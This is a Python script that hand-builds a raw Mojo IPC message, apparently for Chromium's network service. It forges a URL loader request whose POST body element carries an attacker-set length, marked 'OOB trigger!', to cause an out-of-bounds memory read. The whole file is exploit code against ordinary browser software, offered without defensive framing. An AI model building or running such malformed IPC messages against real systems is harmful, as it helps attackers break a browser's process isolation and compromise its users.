import struct, sys
import mojom_pack as mp

# Add extra types to enums/structs
mp.ENUMS |= {'RequestPriority', 'URLRequestReferrerPolicy', 'RequestMode', 'CredentialsMode', 'RedirectMode', 'RequestDestination', 'CorsPreflightPolicy'}
mp.STRUCTS |= {'URLRequest', 'URLRequestBody', 'DataElement', 'MutableNetworkTrafficAnnotationTag', 'FileInfo'}

def hdr_v0(iface_id, name, flags=0):
    return struct.pack('<IIIIII', 24, 0, iface_id, name, flags, 0)
def hdr_v1(iface_id, name, flags, req_id):
    return struct.pack('<IIIIIIQ', 32, 1, iface_id, name, flags, 0, req_id)

class Builder:
    def __init__(self, hdr_size):
        self.b = bytearray(262144)
        self.hs = hdr_size
        self.cur = hdr_size
    def a8(self, x): return (x + 7) & ~7
    def alloc(self, raw, claim=None):
        off = self.a8(self.cur)
        n = len(raw)
        assert off + n <= len(self.b)
        self.b[off:off+n] = raw
        self.cur = self.a8(off + (claim if claim is not None else n))
        return off
    def u32(self, off, v): struct.pack_into('<I', self.b, off, v & 0xffffffff)
    def i32(self, off, v): struct.pack_into('<i', self.b, off, v)
    def u64(self, off, v): struct.pack_into('<Q', self.b, off, v & 0xffffffffffffffff)
    def ptr(self, slot, target):
        assert slot % 8 == 0 and target > slot and (target - slot) % 8 == 0, (hex(slot), hex(target))
        self.u64(slot, target - slot)
    def bytes_arr(self, bs):
        bs = bytes(bs)
        nb = 8 + len(bs)
        return self.alloc(struct.pack('<II', nb, len(bs)) + bs, nb)
    def string(self, s):
        return self.bytes_arr(s.encode('utf-8') if isinstance(s, str) else s)
    def empty_arr(self):
        return self.alloc(struct.pack('<II', 8, 0), 8)

def make_url_struct(w, url_str):
    st = w.alloc(struct.pack('<II', 16, 0) + b'\x00'*8, 16)
    s = w.string(url_str)
    w.ptr(st + 8, s)
    return st

def make_sfc_struct(w, host='127.0.0.1'):
    st = w.alloc(struct.pack('<II', 32, 0) + b'\x00'*24, 32)
    s1 = w.string('http')
    s2 = w.string(host)
    w.ptr(st + 8, s1)
    w.ptr(st + 16, s2)
    w.b[st + 24] = 1
    return st

def make_hh_struct(w):
    st = w.alloc(struct.pack('<II', 16, 0) + b'\x00'*8, 16)
    arr = w.empty_arr()
    w.ptr(st + 8, arr)
    return st

def make_time_struct(w):
    return w.alloc(struct.pack('<Iiq', 16, 0, 0), 16)

def make_filepath_struct(w):
    st = w.alloc(struct.pack('<II', 16, 0) + b'\x00'*8, 16)
    s = w.string('')
    w.ptr(st + 8, s)
    return st

def build_create_loader(url_str, buf_bytes, length_val, tag_nb=16):
    w = Builder(24)  # V0 header (one-way, no assoc handles in params? client is pending_remote non-assoc, loader pending_receiver -> no assoc handles -> V0!)
    P = w.alloc(struct.pack('<II', 48, 0) + b'\x00'*40, 48)
    w.u32(P+8, 0)    # loader handle idx 0
    w.i32(P+12, 1)   # routing_id
    w.i32(P+16, 1)   # request_id
    w.u32(P+20, 0)   # options = kURLLoadOptionNone (0)

    U = w.alloc(struct.pack('<II', 192, 0) + b'\x00'*184, 192)
    w.ptr(P+24, U)
    m = w.string('POST')
    w.ptr(U+8, m)
    u = make_url_struct(w, url_str)
    w.ptr(U+16, u)
    sfc = make_sfc_struct(w)
    w.ptr(U+24, sfc)
    # referrer_policy at U+36 = 0 (valid); bools 0
    # request_initiator U+40 null, isolated_world_origin U+48 null
    ref = make_url_struct(w, '')
    w.ptr(U+56, ref)
    hh = make_hh_struct(w)
    w.ptr(U+64, hh)
    ceh = make_hh_struct(w)
    w.ptr(U+72, ceh)
    w.i32(U+80, 0)   # load_flags = 0
    w.i32(U+84, 0)   # resource_type = 0
    w.i32(U+88, 4)   # priority = kMedium (4)
    # mode U+96 = 0 kSameOrigin, credentials U+100 = 0 kOmit, redirect U+104 = 0 kFollow, destination U+108 = 0 kEmpty
    fi = w.string('')
    w.ptr(U+112, fi)

    # request_body struct at U+120 (Pointer, nullable - provide non-null)
    RB = w.alloc(struct.pack('<II', 32, 0) + b'\x00'*24, 32)
    w.ptr(U+120, RB)
    # elements array: 1 element -> ArrayHeader {nb=16, num_elements=1} + 8B Pointer
    arrOff = w.alloc(struct.pack('<II', 16, 1) + b'\x00'*8, 16)
    w.ptr(RB+8, arrOff)

    # DataElement struct (nb=88)
    DE = w.alloc(struct.pack('<II', 88, 0) + b'\x00'*80, 88)
    w.ptr(arrOff + 8, DE)  # pointer in element slot (arrOff+8 is 8-aligned since arrOff 8-aligned)
    w.i32(DE+8, 6)  # type = kBytes (6)
    b_arr = w.bytes_arr(buf_bytes)
    w.ptr(DE+16, b_arr)
    fp = make_filepath_struct(w)
    w.ptr(DE+24, fp)
    # file U+32 null, blob_uuid U+40 null
    w.u32(DE+48, 0xffffffff); w.u32(DE+52, 0)  # data_pipe_getter null handle
    w.u32(DE+56, 0xffffffff); w.u32(DE+60, 0)  # chunked_data_pipe_getter null handle
    w.u64(DE+64, 0)  # offset = 0
    w.u64(DE+72, length_val)  # length = length_val (OOB trigger!)
    tm = make_time_struct(w)
    w.ptr(DE+80, tm)

    # other nullable pointers in U: throttling_profile_id U+144, fetch_window_id U+152, devtools_request_id U+160, trusted_params U+168, recursive_prefetch_token U+176, trust_token_params U+184 -> all 0 (nullable)
    # check trusted_params null allowed: ReadTrustedParams -> nullable -> 0 ok

    # client handle at P+32 = index 1
    w.u32(P+32, 1); w.u32(P+36, 0)
    # traffic_annotation Pointer at P+40 -> non-null struct nb=tag_nb
    ta = w.alloc(struct.pack('<II', tag_nb, 0) + b'\x00'*(tag_nb - 8), tag_nb)
    w.ptr(P+40, ta)

    body = bytes(w.b[24:w.cur])
    body += b'\x00' * ((8 - len(body) % 8) % 8)
    msg = hdr_v0(0, 0, 0) + body
    return msg

